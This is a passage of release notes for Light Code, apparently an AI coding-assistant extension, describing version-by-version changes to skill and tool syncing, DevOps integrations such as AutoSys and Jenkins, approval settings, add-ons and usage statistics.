- **Fixed: the agent could not read skills kept outside the project.** Skills in S3 bucket folders or the team repository's copy were outside every folder the agent may read: VS Code asked permission for each one, and Fire Code refused them. Every skill and tool folder is now readable without asking.
- **Fixed: after switching the S3 bucket folders off, editing a skill that came from the bucket showed as a conflict.** It is now committed as an ordinary update.
- The team repository needs no S3 bucket: a new user can set up Bitbucket, fill in the panel and press Sync now.
- **Hitting the model's context limit now suggests a new chat with a handoff.** The error offers **New chat with a handoff** (beside + at the top) alongside Compact now: the assistant writes up the chat - goal, decisions, what is done, next steps - and a new chat starts from it, so the work carries on.

## 0.180.0

### Minor Changes

- **Switch the S3 bucket folders off safely once the team repository has everything.** Settings → DevOps → Team repository → *Use the repository instead of the S3 bucket*. **Check** syncs the bucket and the repository, then confirms every skill and tool in the bucket folders is in the repository with the same content, and lists anything that is not (not committed yet, or different). **Switch bucket folders off** is offered only after a clean check, and checks once more before acting. It switches the skills and tools bucket folders off together, and only unticks them: nothing is deleted in the bucket or on disk, and ticking them again in Settings → S3 undoes it. Afterwards new skills and tools are saved in the project's folders and committed to the repository, and what came from the bucket keeps loading from the repository's copy. Both buttons are disabled, with the reason, when no bucket folder is syncing skills or tools.

## 0.179.0

### Patch Changes

- **Fixed: the team repository panel showed false "Not synced - changed both here and in the repository" warnings.** When a colleague's edit reached the repository before your S3 bucket sync brought it to your machine, your unchanged copy was reported as a clash. Now only a file changed on both sides is red. A file that is newer in the repository while yours is unchanged is listed in grey as "Newer in the repository" and clears once the bucket catches up. Line-ending differences (Windows CRLF against LF) and a leading byte-order mark no longer count as changes. Existing sync records carry over; the next sync clears the false warnings.

## 0.178.0

### Patch Changes

- **Fixed: the team repository committed almost nothing when skills and tools live in an S3 bucket.** It committed only the folder new skills are saved in and skipped every file a bucket sync had brought down, so a team keeping its skills and tools in a bucket saw one skill and no tools reach the repository. It now commits everything skills and tools load from - the save folder, the project's `.lightcode` folders and every S3 bucket folder (never the repository's own copy). Two people committing the same bucket file agree rather than conflict, and an edit made in the bucket is committed by the next sync. The same name in two folders on one machine: identical is one file; if they differ, the one Light Code uses is committed and the other is listed under Needs attention. Press **Sync now** once after updating.

## 0.177.0

### Minor Changes

- **AutoSys: runs today or in the last N hours, and who started them.** `autosys_runs` takes a list of jobs and reports each run's start, end, status and exit code, and whether it ran on its schedule, was started **by hand** (with who sent the start and when) or was an automatic retry. It reads the server's run history and event history; where your server keeps those elsewhere, set `autosys.paths.runHistory` / `eventHistory` - the tool says which is missing. A run with no event record is reported as "not known", never guessed.
- **AutoSys Test connection can check a named job.** Fill in *Job to check in Test connection* and the test reads that job's definition - the same request as `<site>/job/<name>` in Postman.
- **Python tools that always ask.** A tool with `__always_ask__ = True` at module level asks before every run for everyone who has it: no "Always allow", and no auto-approve covers it. Ask the assistant to add it when it creates the tool.
- **Banned calls for Python tools.** Settings → Python → *Banned calls*: functions or modules no tool may use (`os.system`, `subprocess`, `someLib.someFunction`). Every tool is checked when it loads and before each call, through import aliases, and refused with the line named.
- **A team repository for skills and tools.** Settings → DevOps → *Team repository for skills and tools*, offered once Bitbucket is set up and using its token: a project, repository, branch (created from the default branch if main is protected) and folder. Existing skills and tools are committed on the first sync, changes are committed as you make them, and colleagues' are brought back every few minutes. Nothing is overwritten - a file changed on both sides is listed, not replaced; a deleted skill or tool stays in the repository. Only your own files are committed, never copies synced from an S3 bucket, so the two syncs cannot bounce files. Included in export/import under DevOps.
- **"Needs attention" shows background failures**: a team repository or bucket sync that failed or skipped a file, and Python tools that did not load, first in Settings → Usage.
- **Fixed: a tool approved in VS Code had to be approved again in Fire Code.** Approved tool code is now one list per Windows user (`%LOCALAPPDATA%light-codeapprovals`), shared by the extension, the Node host and Fire Code; Fire Code's earlier approvals are carried over.
- A skill identical in two folders (yours and a synced copy) is no longer reported as shadowed.

## 0.176.0

### Patch Changes

- **Fixed: AutoSys requests went to the wrong address (HTTP 404).** Every request added /AEWS to the site address, so an address that already ended in /AEWS asked for /AEWS/AEWS/... . The site address is now used exactly as you type it - include the web services prefix, e.g. https://autosys.example.com:9443/AEWS - and only the resource and its query are added (/job-run-info?filter=...). Test connection's Details show the exact address used. If you set request paths by hand in config (autosys.paths), they are unchanged.

## 0.175.0

### Minor Changes

- **"My access is read-only" on every DevOps connection** (AutoSys, Jira, Confluence, Bitbucket, Jenkins). Ticked, the tools that would change something there are left out entirely and the reading tools tell the assistant the access is read-only - so it explains what someone with access would need to do instead of trying, and you are never asked to approve a change the server would refuse.
- **More ways to read AutoSys.** Status can be narrowed by machine ("what is running on host X"), by time ("what failed in the last 6 hours") and to long runners ("running longer than 2 hours", with how long). Finding jobs can be narrowed by machine, owner, box, type, calendar or text in the command ("which jobs call load_gl.sh"). New: `autosys_machines` (machines like autorep -M, with the jobs running on and defined on one), `autosys_schedule` (what starts in a time window or on a day, from start times, days and run calendars), `autosys_calendar` (a calendar's dates, or whether a day is in it) and `autosys_global_variables` (like autorep -G). A server that answers one of these somewhere else is told which address setting to change.
- **Test connection shows its details.** Under the result, **Details** lists every request it made - the gateway's token request first - with the address, HTTP status, response headers and the start of the body; passwords, tokens and secrets are masked, and **Copy details** puts it on the clipboard for whoever runs the service. It opens by itself when the test fails.
- **Clearer sign-in errors from DevOps sites**: messages now name the HTTP status (401 not signed in, 403 forbidden) so they can be compared with Postman, and AutoSys and Jenkins are no longer told about a "personal access token" they do not use.

## 0.174.0

### Patch Changes

- **Fixed: Save SVG and Save PNG on a diagram did nothing** in VS Code and Fire Code. They used a browser download link, which neither window acts on. They now open a Save dialog (VS Code's own; a Windows one in Fire Code, starting in Downloads), show "Saving…" while it works, then say where the file went - or why it could not be saved. In a plain browser they still download.
- **Buttons show they are working.** A button that sends something to Light Code (Save, Test connection, Sync, Send…) now shows a small spinner and a busy cursor until the answer comes back, instead of looking like nothing happened for a few seconds.

## 0.173.0

### Minor Changes

- **Choose which skills go to the team.** Settings → Project → Team skills → *Choose which skills to send*: untick a skill to keep it to yourself. The choice is remembered, the Send button counts what goes, and a skill you untick after sending it is taken back from the pool on the next Send (only your own copy). Check status shows it as "kept to yourself".
- **Defaults for a skill's inputs.** Settings → Skills → a skill → *Defaults for its inputs*: placeholders written `{{name}}` or `<NAME>` are offered as boxes, and any other input can be added by name. The assistant uses them instead of stopping to ask, says which it used, and still asks for anything without a default; a value you give in the chat wins. Kept in your own settings, never in the skill.
- **Fixed: codebase instructions were easy for the model to ignore.** They sat in the middle of a long prompt, followed by thousands of words of tool and mode guidance. They now come last (before only a chat's plan) and are named at the very start, with plainer wording that they apply to every reply.
- **AutoSys through a gateway: paste the sign-in header value yourself.** With *Also send an AutoSys sign-in header* ticked, a new *Header value* field takes the whole value (for example `Basic ` + base64 of username:password). It is sent exactly as stored on every AutoSys call, beside the gateway's Bearer token, in the header you name (for example `x-api-authorization-header-for-service-provider`), and kept in secure storage - the username and password are then not needed.

## 0.172.0

### Patch Changes

- **Fixed: enabling an add-on could fail out of sight and leave no tab.** If starting it threw, the add-on list never came back to Settings, so no Linux tab appeared, and the reason went to the chat behind the Settings page (Fire Code showed nothing at all). Now the add-on stays enabled and its tab appears whatever happens; the reason is shown on the Add-ons tab, with the add-on's log and a **Start again** button; a failure preparing one add-on no longer stops the other MCP servers starting; and a start-up failure when Light Code opens is shown on the Add-ons tab too, with the full error in the log.

## 0.171.0

### Minor Changes

- **Settings → Add-ons** (puzzle piece): installed add-ons, Enable, and the folders to look in - now with **Browse…**. The MCP tab lists only the servers you configured yourself. An add-on's own tab (Linux) shows only while it is enabled - disable it and the tab goes, keeping what you entered - and lists its tools with Ask first / Always allow / Never, changed right there.

## 0.170.0

### Minor Changes

- **Set up SSH key**, one press on a Linux machine that signs in with a password: makes one key for this PC (`.ssh\light-code_ed25519`, reused for every machine), adds its public half to the machine's `authorized_keys` using the stored password, proves the key works, then switches the machine to it. A button only - the assistant cannot call it.
- **An add-on's tab lists the tools it gives the assistant**, with whether each asks first.
- **Add-ons installed globally are found with nothing to set**, also where `npm config set prefix` moved npm's folder, and beside node.exe (nvm-windows).
- **Fixed: "New chat with a handoff" refused straight after a reply** with "A reply is still running": the reply had said it was done but was still saving the chat. The button now waits for that instead of refusing.

## 0.169.0

### Minor Changes

- **Add-ons can bring their own settings tab.** An add-on declares its fields in `package.json` and Light Code draws the tab, with the add-on's own icon; it appears only while the add-on is installed. What you enter is kept in your settings, passwords in secret storage, and the add-on receives them when it starts.
- **New: the Linux add-on** (`npm i -g @chosengeneration/light-code-addon-linux`). Add your Linux machines with short labels on its Linux tab; the assistant can then run read-only commands there (disk, processes, logs, services, containers) and download files to investigate. SSH runs inside Node - no plink, no ssh.exe, no new program - with one sign-in per machine reused and a refused sign-in never retried. Commands that could change a machine are refused before they are sent, and every command is approved like any other tool.

## 0.168.0

### Patch Changes

- Shared code with the Light Code host and Fire Code: `.hubignore` for JupyterHub codebases (Fire Code only).

## 0.167.0

### Minor Changes

- **Add-ons: more tools from Node packages you install.** An add-on is an npm package whose `package.json` carries `"lightCode": { "addon": { "main": "server.js" } }`, where `server.js` is an MCP server. Install it with `npm i -g`, then Settings → MCP → Add-ons lists it; press Enable, read the program it will run, and confirm. Its tools appear as `addon-<name>__<tool>` and are approved like any other tool. Installed is not enabled, an update stays off until you enable the new version, and a repository's own settings can never switch one on. `examples/light-code-addon-hello` in the source is a complete one to copy.
- **Codebase instructions.** Instructions for one codebase that every chat on it gets with every message, ahead of the standing instructions (where they disagree these win; what you say in a chat wins over both). Edit them in Settings → Skills → Codebase instructions. Kept on this machine, not in the repository.
- **Less disk per chat.** Chats on one codebase (Fire Code) now share its checkpoint store, its Python venv and its index bookkeeping, so a new chat no longer adds another copy of the codebase's snapshots or another venv. Rolling back now refuses, rather than deleting files, if a checkpoint cannot be read.

## 0.166.0

### Minor Changes

- **New chat with a handoff.** A button beside + starts a new chat from a handoff of this one, instead of compacting: the assistant writes up the goal, what is done and decided, the current state, open questions and next steps, and the new chat opens with it as its first message. Your own messages are quoted word for word, and the files read and changed and the commands run are listed from the actual tool calls, so nothing important rests on the summary alone. A progress panel shows each step and how much has been written, with Cancel; a failure leaves the chat as it was. The old chat stays in History.
- **This window's debug session is available to Fire Code and the Light Code host on the same machine**, through the same private, per-user link as Copilot - so they can investigate a program you paused here. The link is served whether or not Copilot is available.

## 0.165.0

### Patch Changes

- Shared code with the panel editor added for Fire Code and the browser host; VS Code keeps opening files in its own editor.

## 0.164.0

### Minor Changes

- **Copying a reply keeps its formatting.** Select part of a reply and press Ctrl+C, or use the new **Copy** button on a reply: tables (with borders and a header row), headings, lists, quotes and code paste into Word, OneNote, a wiki or an email as they look in the chat, in dark text on white whatever the editor's theme. Before, a copy carried the theme's colours (white text that vanished in Word) and lost table borders.
- **Confluence pages look like the chat.** The assistant can now write a page as the same Markdown it uses in replies, converted to Confluence's own format: real headings, tables with a header row, code in Confluence's code macro, quotes, lists and links. Before, it had to hand-write Confluence's XHTML, which came out plain. The approval shows the converted page.
- **AutoSys behind Apigee says what goes where.** The token is fetched with the consumer key and secret alone; your AutoSys username and password go only with job calls, never to the token URL. The panel used to read as if the gateway replaced the username and password, and called the key and secret "client id" and "client secret". It now uses Apigee's names and says so; a test pins that the token request carries no AutoSys sign-in.

## 0.163.0

### Minor Changes

- **Every greyed-out button says why.** Hover over one and its tooltip gives the reason - nothing changed since the last save, a field still empty, a reply still running, a feature switched off elsewhere - and usually what to do. Before, 55 controls were disabled with nothing to explain them.
- **DevOps → AutoSys reads as username and password.** The username box now comes before the password and is no longer marked optional; the password field, its placeholder, the panel summary and the Remove button all say "password" instead of "token".

## 0.162.0

### Minor Changes

- **GitHub Copilot as a provider.** If Copilot is signed in to in VS Code, choose the **GitHub Copilot (from VS Code)** preset in Settings → Providers and pick one of the models your Copilot plan offers - no key, URL or certificate. It goes through VS Code's own Language Model API: VS Code makes each request with Copilot's sign-in, Light Code never sees a token, and the first request asks in VS Code whether Light Code may use Copilot. Requests count against your Copilot plan. Fire Code, the Light Code host and the JetBrains plugin on the same machine use it through an open VS Code window with the Light Code extension, over a local pipe only your Windows account can use. Needs a VS Code with tool calling for language models (about 1.95 or later); an older one does not offer the preset.

## 0.161.0

### Minor Changes

- **The fast Rust tools come with the extension on Windows** - `find_files`, `grep_files`, `read_many_files`, `big_file`, `query_table`, `query_sqlite`, `python_library`, `transfer_files` and `archive_files` - from a slim helper (5.6 MB) bundled in the package, without Fire Code installed. `dataframe` stays with Fire Code: when Fire Code is installed its full helper is used instead, as before.
- **The company-directory lookup no longer uses PowerShell.** It ran `powershell -EncodedCommand` with an Active Directory search, which raised a security alert on a managed machine; machines doing the same lookup through the Rust helper raised none. It now goes only through the Rust helper (Windows' own LDAP client), and with no helper it is simply not used. In the background only you are looked up; authors and colleagues are looked up when the usage dashboard is opened.
- **Fire Code: a second chat no longer says the scheduler is stopped.** Only a codebase's first chat runs its schedules, so a job never runs twice; the others said "The scheduler is not running — nothing will fire" and offered a Restart that started a second timer. They now say the first chat runs them, and offer no Restart.

## 0.160.0

### Minor Changes

- **Monthly roll-up of usage statistics.** Three days after a month ends, each machine merges its own day files for that month into one month file, reads it back to check every event is there, and only then deletes those day files - so a year is about a dozen files per person and machine instead of a few hundred, and dashboards over long ranges stay fast on S3 and vector stores. Only a machine's own files are touched; nothing is ever counted twice, even mid-way; a late day for a finished month still counts.

## 0.159.0

### Minor Changes

- **`usage_stats`: the usage data as a tool.** Ask the assistant for any metric the dashboard does not draw - it reads the same data (summary, every use as a row, installed skills and tools, who people are) and works it out with `dataframe`.
- **Usage collection is safe with several windows or chats open at once.** Each session now writes only its own queue files, a day is sent again whenever any of its files grew, and whoever sends a day checks afterwards that nothing changed meanwhile - so no event is lost, none is counted twice, and the one-time import of past chats cannot run twice. No locks, so nothing can be left stuck by a window that closed. The older queue file is moved over automatically.

## 0.158.0

### Minor Changes

- **People on the usage dashboard come from the company directory.** On a domain-joined Windows machine, display name, email, department (the team), title and office are read in the background for you, every author of a skill or tool, and every colleague in the numbers - by Fire Code's Rust helper when it is installed, otherwise a fixed PowerShell script; search only, as the signed-in user. Off a domain, a user-info tool or a skill describing the lookup is used instead.
- **Leaderboard.** Rank authors by most written, most impact (uses × people reached) or most active this period (skills and tools added or updated in the range), with a This period column.

## 0.157.1

### Patch Changes

- **Help: user-info tools for the usage dashboard.** `light_code_help` now says which tool names are found automatically (the `py__` or MCP prefix does not matter - `py__whoami`, `py__get_user_info`, `py__employee_lookup` are; `py__getuserinfo` is not and has to be named in Settings → Usage), and how to have the assistant create a `whoami` tool: the six fields to return, credentials through `__credentials__`, and a skill to teach it the directory.

## 0.157.0

### Minor Changes

- **The usage dashboard collects by itself.** Wherever the team already shares a store - an OpenSearch connection first, then any other vector store, then a team S3 bucket - collection starts without being switched on (Settings → Usage can pick a shared folder instead, or stop it on one machine). The first time, conversations already saved on the machine are imported so the dashboard has history from day one - by Fire Code's Rust helper when it is installed. If a tool that looks users up is available (whoami, user_info, employee_lookup, ...), the assistant calls it once and records your name and team, so the dashboard shows people and a By-team table instead of login names.

## 0.156.0

### Minor Changes

- **Usage dashboard (Settings → Usage).** Which skills and tools are used most, by whom, who writes them, and what has gone unused - for you or the whole team, over 24 hours to a year or any date range, each figure compared with the previous period. It lists problems (the same name with different content, identical skills under two names, near-identical names, failing tools, tools not loaded, skills colleagues use that are missing here) and lets you open or delete unused skills and tools from this project's folder. Collection is off until you choose a shared folder, S3 bucket or vector store the team can reach; only names and times are recorded, never arguments or files.

## 0.155.0

### Minor Changes

- **Large tool results become tables, and joins can be built in steps.** When a tool returns more JSON records than fit in the reply, `dataframe` reads them by the handle in the truncation note - nothing is retyped. `steps` names intermediate results (totals per owner, then join the owners' teams) that later queries can join and alias like any source.

## 0.154.0

### Minor Changes

- **Join data from anywhere with `dataframe`.** A source can now be a SQLite table or read-only query, a JSON file of records, or records the assistant already has (results from Jira, an API call, a mail search) passed straight in - and joined in one SQL query with CSV, Excel and clipboard data.

## 0.153.0

### Minor Changes

- **Search file contents across folders and shares** (`grep_files`, Fire Code's Rust helper): text or a regular expression with context lines, several folders, drives or shares in one search, filtered by file name, extension and date; reads UTF-16 files, and lists every file or folder it could not read with Windows' reason.
- **DFS shares work.** A DFS path was followed to the server behind it and opened there, which can be refused even when the DFS path works for you (a NAS share was never affected). DFS paths, and drive letters mapped onto DFS, are now used exactly as written.

## 0.152.1

### Patch Changes

- **Switching to the lighter prompt is fully automatic.** Adding a search index, or switching on another integration later, now indexes the tool documentation in the background within seconds; before, it waited for an unrelated change, and the hidden tools were found only by name meanwhile.

## 0.152.0

### Minor Changes

- - **Much less context used by tool descriptions when a search index is configured.** The Excel, Outlook, Confluence, Jira, Bitbucket, Jenkins, AutoSys, JupyterHub, S3, API, data and Python tools now keep their full instructions in the documentation index instead of every request: the prompt lists them by name and tells the assistant to look them up with `search_docs` before using them or planning a job. With everything switched on that is about 38,000 tokens of tool definitions down to about 11,000 per request. Without a search index nothing changes.

## 0.151.0

### Minor Changes

- **Proxy for API calls** (Settings → Network): an HTTP and an HTTPS proxy for `http_request`, written with the login in the address (`http://user:password@proxy:8080`) - the password goes into secret storage, never into settings - plus hosts to reach directly. Works for ordinary and negotiate (Kerberos/NTLM) requests.
- Light Code's help now knows the fast Rust tools and where they are available (Fire Code, or VS Code with Fire Code installed), and lists the settings tabs as they are now.

## 0.150.0

### Minor Changes

- **Call REST APIs** (`http_request`): GET and POST with headers, to hosts you name in the chat - give it an API's documentation and it can try the API. Kerberos/NTLM negotiate as your Windows login, a provider profile's auth (an Apigee gateway token), CA and client certificates, and 202 Accepted polled until done. Credentials go in as `${secret:NAME}`, never pasted; every request asks first.
- **Use Python libraries in parallel** (`python_library`): list, describe and call the functions of a library kept in a folder with its DLLs (pricing libraries, say) - thousands of calls at once across worker processes, each with its own interpreter, so the GIL does not serialise them. Tell it the folder, or save it in Settings → Python → Library folders; without one it asks. Lists of lists come back as tables.
- **Data analysis** (`dataframe`): Polars SQL over CSV, Excel sheets and the clipboard - joins across files, grouping, window functions and pivot - with forgiving reading that never drops a value: a column becomes numbers or dates only when all of it converts, and the answer says which columns stayed text and why.
- **VS Code uses Fire Code's Rust tools when Fire Code is installed**: big files, tables, SQLite, dataframes and the Python library pool, with nothing extra in the extension.

## 0.149.0

### Minor Changes

- Shared groundwork for Fire Code's new `query_sqlite` tool (only Fire Code has the Rust helper it uses).

## 0.148.1

### Patch Changes

- **Asking it to message someone in Teams now sends the message.** "Message Ravi about the PR" opens the chat and presses Enter (after you approve, with the same safety checks); only asking for a draft leaves Send to you.

## 0.148.0

### Minor Changes

- **Teams can send, when you say so.** Ask for the message to be sent and `teams_open_chat` presses Enter in Teams for you - only once a Teams window has been in front and steady for a couple of seconds, and still is at that moment. Otherwise nothing is pressed and it tells you the message was not sent. The approval says plainly that it will send.

## 0.147.0

### Minor Changes

- **Merge an approved Bitbucket pull request, and tag it.** `bitbucket_merge_pull_request` merges a pull request once a reviewer has approved it - refused while nobody has, anyone marked it needs-work, it has conflicts or Bitbucket's merge checks say no - and can then create a tag on the merge (e.g. `v1.4.0` on master). Always asks first; never runs in a schedule. It still cannot approve or decline.
- **Tell a colleague in Teams.** `teams_open_chat` (Settings → Tools, off by default) opens a Teams chat with the people you name, the message already typed in - such as the new pull request's link. You press Send; it cannot send by itself. Uses the Teams app installed here and your own account, no Graph API.

## 0.146.1

### Patch Changes

- **The commit-message button carries Light Code's own mark** - the brackets with a purple diamond - instead of the sparkle Copilot uses, so the two can be told apart on the Source Control bar.

## 0.146.0

### Minor Changes

- **Write a commit message from Source Control.** A sparkle button on the Source Control title bar has the model describe your changes - what is staged, when anything is - and puts the message in the commit box to edit. Nothing is committed for you.
- **Bitbucket files can be read behind single sign-on.** Reading a file sent the request to Bitbucket's web `/raw/` address, which a SAML site answers with its login page whatever the token, so pull requests could be listed and files could not. Files are now read through the REST API, like everything else. A login page where data was expected is now reported as single sign-on, naming what to check.

## 0.145.1

### Patch Changes

- **A formatted answer no longer collapses into a paragraph as the reply ends.** When the assistant wrote its answer and then finished with a short summary, the summary replaced the answer on screen. Both now show, the summary below; a summary that only repeats the answer is shown once.

## 0.145.0

### Minor Changes

- **Long chats keep their context.** A model Light Code did not recognise (most gateway aliases, and newer families such as Claude 5, GPT-5, Gemini 3, DeepSeek V3) was treated as a 32k window, so history was summarised after a few steps and only the last dozen messages survived. History is now compacted **only when you say so** - **Compact now** under the token bar, or tick **Compact automatically** beside it - and then only against a window Light Code actually knows. Summaries keep about a third of the window verbatim, and **your own messages word for word**, every time.
- **A reply that hangs is retried.** A request that sends nothing at all for 5 minutes is stopped and sent again, instead of showing "thinking" for ever.
- **Connection problems are retried by themselves.** A dropped connection, a gateway error (5xx), rate limiting (429) or overload is retried up to 3 times, waiting a little longer each time, and the chat says "Retrying in Ns". A rejected key, bad request or certificate problem is never retried. Both numbers are in Settings → Approvals → "Unresponsive or failing model".
- **The chat opens at its newest message** even when the whole transcript arrives at once.
- **Compaction follows the model actually deployed.** A self-hosted model's real window (vLLM's `max_model_len` on `/models`, or the number in its "maximum context length" refusal) is learned and used; a window set on the profile still wins.

## 0.144.0

### Minor Changes

- **Add files to context, as in Copilot.** A button beside the clip lists the workspace - open files first, the current one ticked - and adds the ticked ones as `@` mentions. **Add to Light Code chat** on the Explorer, editor tab and editor menus does the same for what you right-clicked.
- **Drop any file or Outlook email into the chat.** Big logs, PDF, Word, Excel and messages dragged out of Outlook (up to 20 MB) used to be refused with "too large - save it and tell me where"; they are now saved to a temporary folder and read, an email's own attachments included. A long one is cut with its path, and the assistant reads the rest without asking.
- **`outlook_read_email` reads the attachments** - PDF, Word, Excel, attached emails and text; pictures are shown to a model that can see.
- **What you type is kept** when you switch away (Settings, History) and come back, and when the page reloads.
- **Compaction when the token limit is reached.** If the model refuses the conversation as too long, older messages are summarised at once and the request is sent again; if it still cannot fit, the message says what to do. A **Compact now** button under the token bar does it on request.
- **Excel recalculation** (`excel_calculate`): a range, a sheet (Shift+F9), a workbook or everything open (F9, Ctrl+Alt+F9). Reports manual calculation mode and what the cells now show; can select the range.

## 0.143.0

### Patch Changes

- Shared code for Fire Code's fast file tools; nothing changes inside VS Code.

## 0.142.0

### Minor Changes

- The Python tool approval shows which saved credentials a tool reads, and the tool-writing guidance says never to put a password in a tool. Saved credentials themselves are a Fire Code feature.

## 0.141.0

### Minor Changes

- Shared code for Fire Code's JupyterHub codebases; nothing changes inside VS Code. The handbook has a JupyterHub topic.

## 0.140.0

### Minor Changes

- When @ finds no file or folder name matching what you typed, the picker says so instead of disappearing.

## 0.139.0

### Minor Changes

- **"Share API keys with Fire Code" is now "Share credentials with Fire Code"**, because it sends passwords, usernames and tokens as well. The confirmation names what is shared.
- `@payments-api` on its own attaches that codebase's top folder (it used to look for a file called payments-api).
- A search connection's Username can be a saved credential, like its Password.
- Hovering a dropdown, or any choice in it, shows the full text when it is cut short.

## 0.138.0

### Minor Changes

- "Share API keys with Fire Code" retries briefly when Windows refuses or drops the connection, and a failure now says what to do - check Fire Code's Credentials page (the keys may have arrived), update Fire Code, or start both apps the same way (normal or administrator) - instead of a bare EPERM.

## 0.137.0

### Patch Changes

- "Share API keys" reaches Fire Code (the new name of Sun Code), and still reaches older versions. The handbook covers Fire Code. No change in behaviour inside VS Code.

## 0.136.0

### Minor Changes

- A config file starting with a byte-order mark (as Notepad and Windows PowerShell save UTF-8) is read instead of refused as "not valid JSON".
- A shell command that names a file changed since the agent read it - by you or another program - waits for a re-read, as the edit tools already do. Reading commands are unaffected.

## 0.135.0

### Patch Changes

- **`@` finds the file in large codebases.** When a name matched thousands of files, the picker could show only some of them (all job scripts, say) and never the one you meant; files whose names start with what you typed are now always found, nearest first. A slow answer to an earlier keystroke can no longer replace the list either.
- The handbook explains how Sun Code runs schedules for sleeping codebases.

## 0.134.0

### Minor Changes

- `notify` can attach a report file the agent wrote (.md or .html); "Open report" opens it.
- Teal accents get white text; the Review tab has its own icon.
- "Share API keys" reaches Sun Code under its new name (and still reaches Sun Light Code). The handbook covers Sun Code.

## 0.133.0

### Minor Changes

- **Errors after every edit.** An edit's result now tells the assistant the errors and warnings its change produced, from VS Code's own language support (whatever language extensions you have), and the new `get_diagnostics` tool checks any file without running a build. Settings → Tools → Language servers says where they come from.
- **An edit made from a stale read is refused.** If a file changed after the assistant read it — you, another program or another agent edited it — `write_to_file` and `apply_diff` ask it to read again rather than overwrite what is there now.
- **Rollback keeps line endings exactly.** The checkpoint snapshot was affected by a global `core.autocrlf` (true on most Windows machines) and could turn LF files into CRLF on rollback.

## 0.132.0

### Patch Changes

- The handbook explains Sun Light Code's new reach and parallel file tools. No change in behaviour inside VS Code.

## 0.131.0

### Patch Changes

- The handbook explains Sun Light Code's credentials, including bringing keys in from VS Code and from IntelliJ / PyCharm.

## 0.130.0

### Minor Changes

- New command **Light Code: Share API keys with Sun Light Code**: after confirming the list of names, sends this config's keys to Sun, which keeps them encrypted as saved credentials. The handbook (`light_code_help`) explains Sun Light Code, the new Windows app for working on several codebases at once with the same Light Code agent in each. No change in behaviour inside VS Code.

## 0.129.0

### Minor Changes

- Outlook: a busy Outlook is waited out inside each call instead of failing; a request that hangs restarts the helper so the requests after it do not fail too; a restarted Outlook is reconnected automatically; and messages name Outlook rather than Excel. Searching is faster and finds old mail: Outlook filters text and date ranges itself (new `until` and `oldestFirst`), and a long search stops and says so rather than timing out.

## 0.128.1

### Patch Changes

- The exported source's START_HERE.md gives the build order for all three packages; the JetBrains plugin now packs the Node host built from the same commit.

## 0.128.0

### Minor Changes

- A wait tool, so the assistant can check something, wait, and check again — following an AutoSys job, a build or a file until it is ready. Waits are up to 15 minutes each and end the moment you type or react. AutoSys status and job details now take many jobs at once — a list of names, patterns, or both — with a count by status, failures first, and job details limited to the attributes you ask for.

## 0.127.0

### Minor Changes

- AutoSys through an API gateway can also send the AutoSys username and password as HTTP Basic alongside the gateway token, for gateways that check their own token and pass AutoSys's sign-in through. The two go in separate headers, which you name; the panel warns if both would share one.

## 0.126.1

### Patch Changes

- AutoSys: the API gateway settings are saved by the panel's one Save, together with the site address — they had a separate button, so filling everything in and pressing Save left the gateway unsaved and Test connection asking for a password. Typing a token URL switches the gateway on, a refused save is explained in the panel instead of the chat, and Test connection says exactly what it is waiting for.

## 0.126.0

### Minor Changes

- An "Export source code" button beside Help saves the complete Light Code source as a zip — a project that opens in VS Code and builds as it stands, with a START_HERE.md — for continuing development where GitHub cannot be reached.

## 0.125.0

### Minor Changes

- Saving settings on Windows no longer fails with EPERM when another window, antivirus or a sync tool briefly holds the file: the save is retried for a few seconds, and a lasting failure says which file and why. Applies to every file Light Code saves.
- Reply to a specific message (select part of it to quote just that part) and react to replies or to a thought process with 👍, 👎 or 🎯; reactions go with your next message, or at the assistant's next step while it works. AutoSys can sign in through an API gateway such as Apigee: a token from a token URL with a client id and secret and client certificate, sent to the AutoSys API. Saving the AutoSys form no longer erases hand-set request paths.

## 0.124.0

### Minor Changes

- HTTP MCP servers: `${env:NAME}` references are resolved instead of sent literally, an unknown `${…}` is refused, and a server defined by the repository's `.lightcode/config.json` can no longer read your secrets or environment. When Automatic falls back to SSE and both fail, both errors are shown; the form gains a Transport choice; a 401 writes a checklist to the server's log. The global tool timeout now applies to MCP calls.

## 0.123.0

### Minor Changes

- **AutoSys.** Settings → DevOps → AutoSys: the web services address, your username and password,
  and optionally a default job pattern. The assistant can find jobs, read a job's definition and
  status, read its logs, and work out its **dependencies** — what it is waiting for and whether each
  condition is met, and which jobs wait on it. With your permission every time, it can send events
  (force-start, kill, hold, ice, change status and more) and apply JIL to change job definitions.
- **"Always allow" is no longer offered for actions that always ask** — starting builds, AutoSys
  events and JIL, writing to Jira, Confluence and Bitbucket, and others. It used to appear and do
  nothing. Read-only actions can still be always allowed.

## 0.122.1

### Patch Changes

- Settings added by a newer version of Light Code — such as Jenkins — are no longer erased when a
  VS Code window still running an older version saves its settings. After updating, reload every open
  window (Developer: Reload Window) so they all run the same version.

## 0.122.0

### Minor Changes

- **Jenkins.** Settings → DevOps (renamed from Atlassian) → Jenkins: your Jenkins address, an API
  token and your user id — single sign-on users create the token at `<your Jenkins>/me/security`.
  The assistant can find jobs; read a job's recent builds and parameters; read a build's result,
  causes, commits, pipeline stages and failed tests; read its log without loading all of it (the
  end, matching lines, or one stage's failed steps); see the queue and offline agents; and validate a
  local Jenkinsfile with your Jenkins's linter. It can also start and stop builds and **try a local
  Jenkinsfile for real** with Jenkins Replay, waiting for the result — always shown to you first,
  and never from a schedule.
- **Importing settings changes only the sections you tick.** It used to also copy some of the open
  project's settings into your global ones.
- Old packaged extension files are removed when a new one is built.

## 0.121.2

### Patch Changes

- **Running a schedule now always does something.** Pressing Run while a reply is still in progress
  waits for it instead of being silently skipped, and you are told when the run starts and when it
  finishes. A run that hits an error is recorded as failed, with the reason, and you are notified —
  it used to be recorded as a success.
- **The Python tab shows your tools when it opens.** It used to say Python tools were off, and list
  nothing, until a message had been sent.
- **Adding an MCP server starts from an empty form** instead of showing the previous server's script.
- **Clone an MCP server** from its row: the form opens with its settings under a new name, and
  nothing is created until you save.
- **Export and import include the project name and search scope**, applied to the project open on
  the importing machine.
- The built-in help covers all of these.

## 0.121.1

### Patch Changes

- Labelling existing skills and tools no longer guesses who wrote them or which project they belong
  to. Version and last-changed time are still filled in automatically; author and project are added
  only to the files you tick, with the values you choose. Where there is evidence — the git author who
  added the file, or the same text in the team skills index — it is suggested for you to confirm, and
  "Fill ticked rows" labels several at once. Files in the shared bucket folder are left alone unless
  you tick them. Saving an existing unlabelled skill or tool also no longer labels it with your name.

## 0.121.0

### Minor Changes

- **Searches stay in your project.** When the assistant looks up skills and tool documentation —
  its own and the team's — it finds this project's, plus anything that belongs to no project, such
